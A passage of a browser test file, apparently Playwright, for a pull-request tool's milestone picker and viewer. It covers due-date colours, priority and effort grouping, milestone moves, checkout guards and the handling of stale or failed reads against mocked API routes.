  assert.equal(await due.getAttribute('title'), 'Wednesday, January 1, 2020', 'in full, as the queue\'s milestone lines have it');
  await openViewer(p);
  await openPicker(p, 'milestone');
  assert.equal(await p.locator(`${popOf('milestone')} [data-key="2"] .picker-detail`).getAttribute('class'), 'picker-detail due overdue');
  await p.close();
});

// In the picker each milestone's date is at the row's end, in the colour of
// how near it is, so the list reads from the one to reschedule to the ones
// with room: red once past, orange within a week, yellow within two, green.
test('the milestone picker colours each due date by how near it is', { skip }, async () => {
  // Noon on the 10th, local time; the dates are days, read as dueDay reads them.
  const p = await newPage({ clock: new Date(2026, 10, 10, 12).getTime() });
  await p.route('**/api/milestones', (r) => r.fulfill({ json: { ...MILESTONES, milestones: [
    { number: 1, title: 'Past', dueOn: '2026-11-07T00:00:00Z' }, { number: 2, title: 'This week', dueOn: '2026-11-12T00:00:00Z' },
    { number: 3, title: 'Next week', dueOn: '2026-11-19T00:00:00Z' }, { number: 4, title: 'Later', dueOn: '2026-11-25T00:00:00Z' }] } }));
  await p.reload();
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await openPicker(p, 'milestone');
  const dates = await p.$$eval(`${popOf('milestone')} .picker-detail`, (ds) => ds.map((d) => [d.textContent, d.className, getComputedStyle(d).color]));
  assert.deepEqual(dates.map(([text, cls]) => [text, cls]), [
    ['due 3 days ago', 'picker-detail due overdue'], ['due in 2 days', 'picker-detail due soon'],
    ['due in 9 days', 'picker-detail due coming'], ['due in 15 days', 'picker-detail due far']]);
  const colours = [];
  for (const name of ['--fail', '--soon', '--warn', '--add']) colours.push(await colourOf(p, await token(p, name)));
  assert.deepEqual(dates.map(([, , colour]) => colour), colours);
  assert.equal(new Set(colours).size, 4, 'four colours, each its own');
  await p.close();
});

// A repository with no open milestones has nothing to put a pull request on,
// so one on none has no line -- nothing to nudge toward. `data-listed` is on
// the line for a driver to wait on, so that driver has to allow for no line.
test('a pull request on no milestone has no line where the repository has none open', { skip }, async () => {
  const p = await newPage();
  await p.waitForSelector(`${ML}[data-listed]`);
  await p.route('**/api/milestones', (r) => r.fulfill({ json: { ...MILESTONES, milestones: [] } }));
  // The head drawn, and the empty listing answered, before the line is
  // waited out: on a fresh page it is "detached" before anything is drawn,
  // and the head can then draw it, untriaged, before the listing takes it
  // away. CI caught the assertion in between, once, in Firefox (752a503).
  const listed = p.waitForResponse('**/api/milestones');
  await p.reload();
  await listed;
  await p.waitForSelector('#pr-head .meta.pr-state');
  await p.waitForSelector(ML, { state: 'detached', timeout: 5_000 });
  const rows = await p.$$eval('#pr-head > *', (rs) => rs.map((r) => r.className));
  assert.ok(!rows.some((r) => r.includes('pr-milestone')), rows.join(' | '));
  await p.close();
  // One on a milestone keeps its line there: it says where the pull request is.
  const q = await newPage({ st: onFour });
  await q.route('**/api/milestones', (r) => r.fulfill({ json: { ...MILESTONES, milestones: [] } }));
  await q.reload();
  await q.waitForSelector(`${ML}[data-listed]`);
  assert.equal(await q.locator(`${ML} .ms-name`).textContent(), 'Needed soon');
  await q.close();
});

// The head is redrawn only when what it is drawn from changes, and the due
// date counts from the day: a pane left open overnight said "due today" past
// the day, until something else redrew it.
test('a milestone due today says it is overdue once the day has passed', { skip }, async () => {
  // Two minutes to midnight, local time; the date is the 10th wherever the
  // milestone was set, as dueDay reads an hour from 00 to 08 UTC.
  const p = await newPage({ clock: new Date(2026, 10, 10, 23, 58).getTime(),
    st: { ...status, pr: { ...pr, milestone: { number: 2, title: 'v0.1', dueOn: '2026-11-10T08:00:00Z' } } } });
  const due = p.locator(`${ML} > .due`);
  assert.equal(await due.textContent(), 'due today');
  const polled = p.waitForResponse('**/api/status');
  await p.clock.fastForward(3 * 60_000);
  await polled;
  await p.waitForSelector(`${ML} > .due.overdue`);
  await p.close();
});

// The line does what a tab does, from a row of its own: a press shows the
// viewer in the body with no tab lit, and a second press, or any tab, goes
// back -- to the tab it was opened over.
test('pressing the milestone line opens the viewer in the body, and a second press or a tab closes it', { skip }, async () => {
  const p = await newPage({ st: onFour });
  await p.waitForSelector(`${ML}[data-listed]`);
  await p.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await p.locator(ML).click();
  await p.waitForSelector('#pr-body .ms-pick');
  assert.equal(await p.locator(ML).getAttribute('aria-expanded'), 'true');
  assert.equal(await p.locator(ML).getAttribute('class'), 'pr-milestone on');
  assert.equal(await p.locator('#pr-head .tab.on').count(), 0, 'no tab is the one showing');
  assert.equal(await p.locator('#pr-head .tab').count(), 3, 'and the tabs are all still there, on their row');
  assert.deepEqual(p.milestoneAsks, [{ number: 4, fresh: true }], 'read from GitHub as it opens');
  await p.locator(ML).click();
  await p.waitForSelector('#pr-body .ms-pick', { state: 'detached' });
  assert.equal(await p.locator('#pr-head .tab.on').textContent(), 'Files (0/2)', 'back on the tab it was opened over');
  assert.equal(await p.locator(ML).getAttribute('aria-expanded'), 'false');
  await p.locator(ML).click();
  await p.waitForSelector('#pr-body .ms-pick');
  await p.locator('#pr-head .tab', { hasText: 'Detail' }).click();
  await p.waitForSelector('#pr-body .body.md');
  assert.equal(await p.locator('#pr-body .ms-pick').count(), 0);
  assert.equal(await p.locator(ML).getAttribute('aria-expanded'), 'false');
  await p.close();
});

// What the viewer is for: the milestone's open pull requests in the order to
// work them -- by priority, then by effort, each read from its label, the
// unjudged last -- with the one on screen marked and every other a Switch.
test('the viewer lists the milestone\'s pull requests by priority and then effort, under coloured headings', { skip }, async () => {
  const p = await newPage({ st: onFour });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await p.waitForSelector('#pr-body .ms-row');
  assert.deepEqual(await viewerHeads(p), ['High · XL', 'High · S', 'No priority · M', 'No priority · No effort']);
  assert.deepEqual(await viewerRows(p), [30, 12, 32, 31]);
  assert.deepEqual(await p.locator('#pr-body .ms-kind').allTextContents(), ['PRs 4', 'Issues 2']);
  assert.deepEqual(await p.$$eval('#pr-body .ms-kind', (bs) => bs.map((b) => b.getAttribute('aria-pressed'))), ['true', 'false']);
  // The status line: green, and nothing to move.
  assert.equal(await p.locator('#pr-body .ms-standing').getAttribute('class'), 'ms-standing on');
  assert.equal(await p.locator('#pr-body .ms-where').textContent(), '#12 is on this milestone');
  assert.equal(await p.locator('#pr-body .ms-move').count(), 0);
  // What the milestone holds, as the queue's lines say it.
  assert.equal(await p.locator('#pr-body .ms-sum').innerText(), '5 of 11 done\n2 merged');
  assert.equal(await p.locator('#pr-body .ms-desc').textContent(), 'Before other people use it.');
  // The one on screen is marked, and is no Switch; the others each are.
  const here = p.locator('#pr-body .ms-row[data-number="12"]');
  assert.equal(await here.getAttribute('aria-current'), 'true');
  assert.equal(await here.locator('.tag.here').textContent(), 'here');
  assert.equal(await here.locator('.pr-go').count(), 0);
  assert.equal(await p.locator('#pr-body .ms-row .pr-go').count(), 3);
  assert.equal(await here.locator('.tag.pull').getAttribute('href'), `${REPO}/pull/12`);
  // A heading's parts wear the colour of their place: High is the second of
  // its scale and XL the first of its own, and a value nobody set is blue.
  const colours = await p.$$eval('#pr-body .ms-head', (hs) => hs.map((h) => [...h.querySelectorAll('[class^="level-"]')].map((s) => getComputedStyle(s).color)));
  const level = async (n) => colourOf(p, await styleOf(p, '#pr-body .ms-groups', `--level-${n}`));
  assert.deepEqual(colours[0], [await level(2), await level(1)]);
  assert.deepEqual(colours[3], [await level(0), await level(0)]);
  // A row says what its heading does not: whether it can merge, a review, an
  // effort guessed from its size where none is recorded, its other labels --
  // and where a value was read from an older label, that label, in italics.
  assert.equal(await p.locator('#pr-body .ms-row[data-number="30"] .pr-merge').getAttribute('class'), 'pr-merge conflicts');
  assert.equal(await p.locator('#pr-body .ms-row[data-number="30"] .ms-guess').count(), 0, 'its effort is recorded');
  assert.equal(await p.locator('#pr-body .ms-row[data-number="31"] .ms-guess').textContent(), '~M');
  assert.deepEqual(await p.locator('#pr-body .ms-row[data-number="31"] .tag.label').allTextContents(), ['bug']);
  assert.equal(await p.locator('#pr-body .ms-row[data-number="32"] .ms-old').textContent(), 'Size: M');
  assert.equal(await p.locator('#pr-body .ms-row[data-number="32"] .pr-review').textContent(), 'approved');
  assert.equal(await p.locator('#pr-body .ms-row[data-number="12"] .tag.label').count(), 0, 'Priority: High and Effort: S are the heading\'s to say');
  await p.close();
});

// Pull requests alone until the issues are asked for; each kind is its own
// button, pressed or not, and what is pressed is remembered as Wrap is.
test('the issues are listed when asked for, in the same groups, and the choice is remembered', { skip }, async () => {
  const p = await newPage({ st: onFour });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await p.waitForSelector('#pr-body .ms-row');
  await p.locator('#pr-body .ms-kind[data-kind="issues"]').click();
  assert.deepEqual(await viewerHeads(p), ['Urgent · No effort', 'High · XL', 'High · S', 'No priority · M', 'No priority · No effort']);
  assert.deepEqual(await viewerRows(p), [40, 30, 12, 32, 31, 41]);
  assert.equal(await p.evaluate(() => localStorage.getItem('prcoder:milestone-kinds')), 'pulls issues');
  // When a row last moved is under its button, so an issue with nothing else
  // to say -- its one label is its heading's -- has no third line.
  const bare = p.locator('#pr-body .ms-row.issue[data-number="40"]');
  assert.match(await bare.locator('.ms-aside .age').textContent(), / ago$/);
  assert.equal(await bare.locator('.ms-facts').isVisible(), false);
  assert.equal(await p.locator('#pr-body .ms-facts .age').count(), 0);
  // An issue with a pull request under way says so, by the chip that links to it.
  const under = p.locator('#pr-body .ms-row.issue[data-number="41"] .ms-facts .tag.pull');
  assert.equal(await under.textContent(), 'PR #31');
  assert.equal(await under.getAttribute('href'), `${REPO}/pull/31`);
  await p.reload();
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await p.waitForSelector('#pr-body .ms-row');
  assert.deepEqual(await p.$$eval('#pr-body .ms-kind', (bs) => bs.map((b) => b.getAttribute('aria-pressed'))), ['true', 'true'], 'across a reload');
  await p.locator('#pr-body .ms-kind[data-kind="pulls"]').click();
  assert.deepEqual(await viewerRows(p), [40, 41], 'issues alone');
  // The last one pressed off turns the other on: the list is never of nothing.
  await p.locator('#pr-body .ms-kind[data-kind="issues"]').click();
  assert.deepEqual(await p.$$eval('#pr-body .ms-kind', (bs) => bs.map((b) => b.getAttribute('aria-pressed'))), ['true', 'false']);
  assert.deepEqual(await viewerRows(p), [30, 12, 32, 31]);
  await p.close();
});

// The two things a row is for: Switch checks its pull request out here, under
// the guard every Switch has, and an issue's ▶ types it into the coding agent
// with its link, not sent.
test('Switch checks a row\'s pull request out, and an issue\'s ▶ types it into the coding agent with its link', { skip }, async () => {
  const p = await newPage({ st: onFour });
  const typed = [];
  await p.routeWebSocket('**/pty', (ws) => ws.onMessage((m) => {
    const msg = JSON.parse(m);
    if (msg.type === 'input') typed.push(msg.data);
  }));
  const switched = [];
  await p.route('**/api/pr/switch', (r) => { switched.push(r.request().postDataJSON()); return r.fulfill({ json: onFour }); });
  await p.reload();
  await p.waitForSelector(`${ML}[data-listed]`);
  await p.evaluate(() => localStorage.setItem('prcoder:milestone-kinds', 'pulls issues'));
  await p.reload();
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await p.waitForSelector('#pr-body .ms-row.issue');
  await p.locator('#pr-body .ms-row.issue[data-number="40"] .ms-type').click();
  for (let i = 0; !typed.length && i < 100; i++) await new Promise((r) => setTimeout(r, 50));
  assert.deepEqual(typed, [`Drop everything for this (${REPO}/issues/40)`], 'typed, with no return on the end');
  await p.locator('#pr-body .ms-row[data-number="30"] .pr-go').click();
  await p.waitForFunction(() => document.querySelector('#notices > li[data-kind="switched"]'));
  assert.deepEqual(switched, [{ url: `${REPO}/pull/30` }]);
  await p.close();

  // With uncommitted work a checkout would be refused, so no row offers one.
  const q = await newPage({ st: { ...onFour, dirtyFiles: ['a.js'] } });
  await q.waitForSelector(`${ML}[data-listed]`);
  await openViewer(q);
  await q.waitForSelector('#pr-body .ms-row');
  assert.deepEqual(await q.$$eval('#pr-body .ms-row .pr-go', (bs) => bs.map((b) => [b.disabled, b.title])),
    Array(3).fill([true, 'Commit or stash your changes first']));
  await q.close();
});

// A Switch from the viewer lands on the pull request chosen, on its Detail.
test('a move to another pull request closes the viewer onto its description', { skip }, async () => {
  const p = await newPage({ clock: true, st: onFour });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  const other = { ...pr, url: `${REPO}/pull/999`, number: 999, title: 'Another pull request', milestone: { number: 4, title: 'Needed soon', dueOn: null } };
  await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: other } }));
  const polled = p.waitForResponse('**/api/status');
  await p.clock.fastForward(61_000);
  await polled;
  await p.locator('#pr-head .pr-title', { hasText: 'Another pull request' }).waitFor();
  assert.equal(await p.locator('#pr-body .ms-pick').count(), 0);
  assert.match(await p.locator('#pr-head .tab.on').textContent(), /^Detail/);
  await p.close();
});

// GitHub's `ready` is ready to merge into the base, which for a pull request
// built on another is that one and not the default branch. The viewer says so
// as the PRs tab does, from the list the Stack tab reads.
test('a pull request built on others reads stacked in the viewer, not ready', { skip }, async () => {
  const listed = (number, base) => ({ number, title: `#${number}`, url: `${REPO}/pull/${number}`, isDraft: false, isCrossRepository: false,
    headRefName: `branch-${number}`, baseRefName: base });
  const p = await newPage({ st: onFour, prs: [listed(30, 'branch-32'), listed(32, 'branch-31'), listed(31, 'main')] });
  const view = viewOf(4);
  const based = { 30: 'branch-32', 32: 'branch-31' };
  await p.route('**/api/milestone', (r) => r.fulfill({ json: { ...view,
    pulls: view.pulls.map((q) => ({ ...q, merge: 'ready', baseRefName: based[q.number] ?? q.baseRefName })) } }));
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await p.waitForSelector('#pr-body .ms-row');
  const word = (n) => p.$eval(`#pr-body .ms-row[data-number="${n}"] .pr-merge`, (w) => [w.textContent, w.className]);
  assert.deepEqual(await word(30), ['stacked (2)', 'pr-merge stacked'], 'on #32, which is on #31');
  assert.deepEqual(await word(32), ['stacked (1)', 'pr-merge stacked']);
  assert.deepEqual(await word(31), ['ready', 'pr-merge ready'], 'into the default branch');
  await p.close();
});

// The viewer has no way back but its line, so it does not outlive it: a pull
// request on no milestone whose repository's last open milestone has gone.
test('the viewer closes when its line goes, back to the tab it was opened over', { skip }, async () => {
  const p = await newPage({ clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  await p.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await openViewer(p);
  await p.waitForSelector('#pr-body .ms-row');
  // Off the line first: the pointer is still where it pressed it, and each
  // redraw puts a new line under a pointer that has not moved, which the
  // browser counts as reaching it -- whenever it gets round to saying so.
  await p.mouse.move(0, 0);
  await p.route('**/api/milestones', (r) => r.fulfill({ json: { ...MILESTONES, milestones: [] } }));
  // Reaching for the line reads the list again, ten seconds after the last read.
  await p.clock.fastForward(11_000);
  const read = p.waitForResponse('**/api/milestones');
  await p.locator(ML).hover();
  await read;
  await p.waitForSelector(ML, { state: 'detached' });
  assert.equal(await p.locator('#pr-body .ms-pick').count(), 0);
  assert.match(await p.locator('#pr-head .tab.on').textContent(), /^Files/);
  assert.equal(await isPickerOpen(p, 'milestone'), false);
  await p.close();
});

// The pie in the viewer is the queue lines' pie, and opens the same breakdown.
test('the viewer\'s pie opens the milestone\'s breakdown, as a queue line\'s does', { skip }, async () => {
  const p = await newPage({ st: onFour });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  const pie = p.locator('#pr-body .ms-sum .breakdown');
  await pie.waitFor();
  assert.equal(await pie.getAttribute('title'), '5 of 11 done: 2 pull requests merged, 3 issues closed');
  await pie.click();
  await p.waitForSelector('.milestone-pop:popover-open');
  assert.match(await p.locator('.milestone-pop').innerText(), /5 of 11 done, leaving out the 1 pull request closed without merging/);
  await p.keyboard.press('Escape');
  await p.waitForSelector('.milestone-pop:popover-open', { state: 'detached' }).catch(() => {});
  assert.equal(await p.locator('.milestone-pop:popover-open').count(), 0);
  await p.close();
});

// Which milestone the viewer opens on: the pull request's own, and for one on
// none the last one looked at in this page -- a pull request that will never
// have a milestone is still somewhere to look for the next thing from.
test('the viewer opens on the pull request\'s own milestone, or on the last one looked at for a pull request on none', { skip }, async () => {
  const p = await newPage({ clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  assert.equal(await milestoneOn(p), '', 'nothing looked at yet: what is on none');
  await pickRow(p, 'milestone', '4');
  await p.waitForSelector(`${VP}[data-on="4"]`);
  const move = async (to) => {
    await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: to } }));
    const polled = p.waitForResponse('**/api/status');
    await p.clock.fastForward(61_000);
    await polled;
    await p.locator('#pr-head .pr-title', { hasText: to.title }).waitFor();
    await openViewer(p);
  };
  await move({ ...pr, url: `${REPO}/pull/999`, number: 999, title: 'Another on none' });
  assert.equal(await milestoneOn(p), '4', 'where the last look was');
  assert.equal(await p.locator('#pr-body .ms-where').textContent(), '#999 is on no milestone');
  assert.equal(await p.locator('#pr-body .ms-move').textContent(), 'Add it here');
  await move({ ...pr, url: `${REPO}/pull/1000`, number: 1000, title: 'One on v1.0', milestone: { number: 1, title: 'v1.0', dueOn: '2026-11-01T00:00:00Z' } });
  assert.equal(await milestoneOn(p), '1', 'its own, whatever was looked at before');
  assert.equal(await p.locator('#pr-body .ms-standing').getAttribute('class'), 'ms-standing on');
  await p.close();
});

// The picker chooses what to look at and writes nothing: the status line says
// how the pull request stands to it, and its button is what moves it there.
test('choosing a milestone to look at moves nothing, and the status line\'s button moves the pull request there', { skip }, async () => {
  const p = await newPage();
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  // On no milestone, it opens on what is on none: yellow, and nowhere to move to.
  assert.equal(await milestoneOn(p), '');
  assert.equal(await p.locator(`${VP} .picker-value`).textContent(), 'No milestone');
  await p.waitForSelector('#pr-body .ms-row');
  assert.deepEqual(await viewerRows(p), [50]);
  assert.equal(await p.locator('#pr-body .ms-sum').innerText(), '2 open on no milestone');
  assert.equal(await p.locator('#pr-body .ms-standing').getAttribute('class'), 'ms-standing none');
  assert.equal(await p.locator('#pr-body .ms-where').textContent(), '#12 is on no milestone');
  assert.equal(await p.locator('#pr-body .ms-move').count(), 0);
  assert.equal(await p.locator('#pr-body .ms-head').count(), 0, 'nobody has judged anything there, so no heading says so');
  // Look at one: still nothing sent, and the offer to add it there.
  await pickRow(p, 'milestone', '4');
  await p.waitForSelector('#pr-body .ms-row[data-number="30"]');
  assert.equal(await isPickerOpen(p, 'milestone'), false, 'a pick shuts the list');
  assert.equal(await milestoneOn(p), '4');
  assert.deepEqual(p.milestoneAsks, [{ number: null, fresh: true }, { number: 4, fresh: false }]);
  assert.equal(p.milestonePicks, undefined, 'nothing went to GitHub');
  assert.equal(await p.locator(ML).getAttribute('class'), 'pr-milestone untriaged on', 'the line still says none');
  assert.equal(await p.locator('#pr-body .ms-move').textContent(), 'Add it here');
  await p.locator('#pr-body .ms-move').click();
  await p.waitForSelector('#pr-body .ms-standing.on');
  assert.deepEqual(p.milestonePicks, [{ url: pr.url, number: 4 }]);
  assert.equal(await p.locator(`${ML} .ms-name`).textContent(), 'Needed soon', 'the line takes GitHub\'s answer, without a poll');
  assert.deepEqual(p.milestoneAsks.at(-1), { number: 4, fresh: true }, 'and what is on it is read again');
  // Looking at another: red, with where it is, and the move.
  await pickRow(p, 'milestone', '1');
  await p.waitForSelector('#pr-body .ms-standing.other');
  assert.match(await p.locator('#pr-body .ms-where').textContent(), /^#12 is on Needed soon$/);
  assert.equal(await p.locator('#pr-body .ms-move').textContent(), 'Move it here');
  await p.locator('#pr-body .empty', { hasText: /^No open pull requests on this milestone\.$/ }).waitFor();
  // And at none: the move is taking it off.
  await pickRow(p, 'milestone', '');
  await p.waitForSelector('#pr-body .ms-move');
  assert.equal(await p.locator('#pr-body .ms-move').textContent(), 'Take it off Needed soon');
  await p.locator('#pr-body .ms-move').click();
  await p.waitForSelector('#pr-body .ms-standing.none');
  assert.deepEqual(p.milestonePicks, [{ url: pr.url, number: 4 }, { url: pr.url, number: null }]);
  await p.waitForSelector(`${ML}.untriaged`);
  await p.close();
});

// A move's read of the milestones, for the line's pie, has to begin after the
// move: one already under way as the move is made -- the fresh read the picker
// starts as it opens -- may have been sent before it, so the move waits for it
// and reads again rather than taking its answer.
test('a move reads the milestones again after a read that was under way as it was made', { skip }, async () => {
  const p = await newPage({ clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  const log = [];
  let release;
  const held = new Promise((r) => { release = r; });
  await p.route('**/api/milestones', async (r) => {
    log.push('milestones');
    if (log.filter((x) => x === 'milestones').length === 1) await held;
    return r.fulfill({ json: MILESTONES });
  });
  await p.route('**/api/pr/milestone', (r) => {
    log.push('move');
    return r.fulfill({ json: { milestone: MILESTONES.milestones.find((m) => m.number === 4) } });
  });
  await p.clock.fastForward(11_000);
  const reading = p.waitForRequest('**/api/milestones');
  await openViewer(p);
  await pickRow(p, 'milestone', '4');
  await reading;
  await p.locator('#pr-body .ms-move').click();
  await p.waitForSelector('#pr-body .ms-standing.on');
  assert.deepEqual(log, ['milestones', 'move']);
  // The response, not the request: the request is seen before the route logs it.
  const again = p.waitForResponse((r) => r.url().endsWith('/api/milestones') && log.length === 3);
  release();
  await again;
  assert.deepEqual(log, ['milestones', 'move', 'milestones']);
  await p.close();
});

// A read of a milestone sent before a move and answered after the move's own
// read has landed is from before the move: it is dropped, not filed over the
// newer list, which would take the pull request just moved back out of it.
test('a read of a milestone sent before a move does not put the list back when it lands after', { skip }, async () => {
  const p = await newPage();
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await p.waitForSelector('#pr-body .ms-row');
  let release;
  const held = new Promise((r) => { release = r; });
  let asks = 0;
  await p.route('**/api/milestone', async (r) => {
    asks += 1;
    const v = viewOf(r.request().postDataJSON().number);
    if (asks > 1) return r.fulfill({ json: v });
    await held;
    return r.fulfill({ json: { ...v, pulls: v.pulls.filter((x) => x.number !== 12) } });
  });
  const slow = p.waitForRequest('**/api/milestone');
  await pickRow(p, 'milestone', '4');
  await slow;
  await p.locator('#pr-body .ms-move').click();
  await p.waitForSelector('#pr-body .ms-row[data-number="12"]');
  const late = p.waitForResponse('**/api/milestone');
  release();
  await late;
  // The answer's then and the repaint after it run once the response is in.
  await p.evaluate(() => new Promise((r) => setTimeout(r, 100)));
  assert.ok((await viewerRows(p)).includes(12), 'the list read after the move stays');
  assert.equal(asks, 2);
  await p.close();
});

/** The pane moved to `next` by the poll, as a checkout in the terminal would: the page needs `clock: true`. */
const pollTo = async (p, next) => {
  await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: next } }));
  const polled = p.waitForResponse('**/api/status');
  await p.clock.fastForward(61_000);
  await polled;
  await p.waitForSelector(`${ML}[data-pr="${next.url}"]`);
};
const OTHER_PR = { ...pr, url: pr.url.replace(/\d+$/, '13'), number: 13, milestone: null };

// What was picked is kept while that pull request is on screen: one left and
// come back to opens on its own milestone, not on what was picked before.
test('a pull request come back to opens the viewer on its own milestone, not the one picked before', { skip }, async () => {
  const mine = { ...pr, milestone: { number: 4, title: 'Needed soon', dueOn: null } };
  const p = await newPage({ st: { ...status, pr: mine }, clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  assert.equal(await milestoneOn(p), '4');
  await pickRow(p, 'milestone', '1');
  await p.waitForSelector(`${VP}[data-on="1"]`);
  await pollTo(p, OTHER_PR);
  await pollTo(p, mine);
  await openViewer(p);
  assert.equal(await milestoneOn(p), '4');
  await p.close();
});

// A pull request on none opens on the last milestone looked at, but only one
// the picker lists open: the server shows it no other, and the last pick can be
// another pull request's own closed milestone, which opened on an error.
test('a pull request on no milestone does not open the viewer on another\'s closed milestone', { skip }, async () => {
  const mine = { ...pr, milestone: { number: 9, title: 'Long gone', dueOn: null } };
  const p = await newPage({ st: { ...status, pr: mine }, clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await pickRow(p, 'milestone', '4');
  await p.waitForSelector(`${VP}[data-on="4"]`);
  await pickRow(p, 'milestone', '9');
  await p.waitForSelector(`${VP}[data-on="9"]`);
  await pollTo(p, OTHER_PR);
  await openViewer(p);
  assert.equal(await milestoneOn(p), '');
  assert.deepEqual(p.milestoneAsks.at(-1), { number: null, fresh: true });
  await p.close();
});

// A pull request on another milestone with a date says the date in the status
// line, since that is what the move would be weighed against.
test('the status line says when the pull request\'s own milestone is due', { skip }, async () => {
  const p = await newPage({ st: { ...status, pr: { ...pr, milestone: { number: 1, title: 'v1.0', dueOn: '2020-01-01T00:00:00Z' } } } });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await pickRow(p, 'milestone', '4');
  await p.waitForSelector('#pr-body .ms-standing.other');
  assert.match(await p.locator('#pr-body .ms-where').textContent(), /^#12 is on v1\.0, due \d+ years ago$/);
  assert.equal(await p.locator('#pr-body .ms-where .due').getAttribute('class'), 'due overdue');
  const dot = await styleOf(p, '#pr-body .ms-standing .ms-dot', 'background-color');
  assert.equal(dot, await colourOf(p, await token(p, '--fail')));
  await p.close();
});

// The list is the repository's, and a read that lands after the pane has moved
// to another is dropped. That has to leave the new repository's list on its way
// rather than nothing until the next poll, with reaching for the line throttled.
test('moving to another repository during a read of the milestones reads them again for it', { skip }, async () => {
  const p = await newPage({ clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  let release;
  const held = new Promise((r) => { release = r; });
  const asked = [];
  await p.route('**/api/milestones', async (r) => {
    asked.push(Date.now());
    if (asked.length === 1) { await held; return r.fulfill({ json: MILESTONES }); }
    return r.fulfill({ json: { repo: 'o/elsewhere', milestones: [{ number: 8, title: 'Theirs', dueOn: null }] } });
  });
  await p.clock.fastForward(11_000);
  const first = p.waitForRequest('**/api/milestones');
  await p.locator(ML).hover();
  await first;
  await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: { ...pr, url: 'https://github.com/o/elsewhere/pull/5', number: 5 } } }));
  const polled = p.waitForResponse('**/api/status');
  await p.clock.fastForward(61_000);
  await polled;
  await p.waitForSelector(`${ML}[data-pr$="/o/elsewhere/pull/5"]:not([data-listed])`);
  const again = p.waitForRequest('**/api/milestones');
  release();
  await again;
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  assert.deepEqual(await pickerRows(p, 'milestone'), ['No milestone', 'Theirs']);
  assert.equal(asked.length, 2);
  await p.close();
});

// Read when the repository changes, not on every paint: a failed read is not
// tried again by each poll that repaints, only by reaching for the line.
test('a failed read of the milestones waits for the line to be reached before trying again', { skip }, async () => {
  const p = await newPage({ clock: true });
  let asked = 0;
  await p.unroute('**/api/milestones');
  await p.route('**/api/milestones', (r) => { asked += 1; return asked === 1 ? r.fulfill({ status: 500, json: { error: 'no' } }) : r.fulfill({ json: MILESTONES }); });
  await p.reload();
  await p.waitForSelector(ML);
  await p.waitForTimeout(200);
  const before = asked;
  assert.ok(before >= 1, 'the read was made');
  await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: { ...pr, title: 'Retitled on GitHub' } } }));
  const polled = p.waitForResponse('**/api/status');
  await p.clock.fastForward(61_000);
  await polled;
  await p.locator('#pr-head .pr-title', { hasText: 'Retitled on GitHub' }).waitFor();
  assert.equal(asked, before, 'a repaint did not read them again');
  await p.locator(ML).hover();
  await p.waitForSelector(`${ML}[data-listed]`);
  await p.close();
});

// The ten seconds between reads were one clock for every repository, so a
// list read for one held up the retry of another's failed first read, and the
// picker offered nothing until they had passed.
test('a failed read for a new repository is tried again as soon as the line is reached', { skip }, async () => {
  const p = await newPage({ clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  // A fresh list for this repository, read now, starts the ten seconds.
  await p.clock.fastForward(11_000);
  const read = p.waitForResponse('**/api/milestones');
  await p.locator(ML).hover();
  await read;
  let asked = 0;
  await p.route('**/api/milestones', (r) => {
    asked += 1;
    return asked === 1 ? r.fulfill({ status: 500, json: { error: 'no' } })
      : r.fulfill({ json: { repo: 'o/elsewhere', milestones: [{ number: 8, title: 'Theirs', dueOn: null }] } });
  });
  await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: { ...pr, url: 'https://github.com/o/elsewhere/pull/5', number: 5 } } }));
  // Coming back to the tab polls at once, ten seconds after the first poll:
  // the move lands well inside the ten seconds of that read.
  const failed = p.waitForResponse('**/api/milestones');
  await p.mouse.move(0, 0);
  await p.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));
  await p.clock.runFor(100);
  await failed;
  await p.waitForSelector(`${ML}[data-pr$="/o/elsewhere/pull/5"]:not([data-listed])`);
  await p.locator(ML).hover();
  await p.waitForSelector(`${ML}[data-listed]`, { timeout: 5_000 });
  await openViewer(p);
  assert.deepEqual(await pickerRows(p, 'milestone'), ['No milestone', 'Theirs']);
  assert.equal(asked, 2);
  await p.close();
});

// While a move is on its way the button says so and takes no second press.
// That was a `disabled` on one node once, gone with any repaint: a poll
// brought back an enabled control, as if the move had been undone, with a
// second one there to be made.
test('a move on its way survives a repaint, its button disabled and saying so', { skip }, async () => {
  const p = await newPage({ clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await pickRow(p, 'milestone', '4');
  await p.waitForSelector('#pr-body .ms-move');
  let release;
  const held = new Promise((r) => { release = r; });
  await p.route('**/api/pr/milestone', async (r) => { await held; return r.fulfill({ json: { milestone: { number: 4, title: 'Needed soon', dueOn: null } } }); });
  await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: { ...pr, title: 'Retitled on GitHub' } } }));
  const sent = p.waitForRequest('**/api/pr/milestone');
  await p.locator('#pr-body .ms-move').click();
  await sent;
  const polled = p.waitForResponse('**/api/status');
